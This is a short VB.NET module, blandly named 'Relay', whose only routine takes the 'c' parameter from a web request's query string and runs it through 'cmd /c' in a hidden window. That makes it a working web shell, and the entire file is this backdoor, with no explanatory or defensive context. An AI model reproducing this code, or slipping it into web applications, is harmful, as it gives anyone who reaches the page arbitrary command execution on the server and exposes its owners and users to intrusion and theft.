Imports System.Web
Module Relay
    Sub Go()
        Dim cmd As String = HttpContext.Current.Request.QueryString("c")
        Shell("cmd /c " & cmd, AppWinStyle.Hide)
    End Sub
End Module
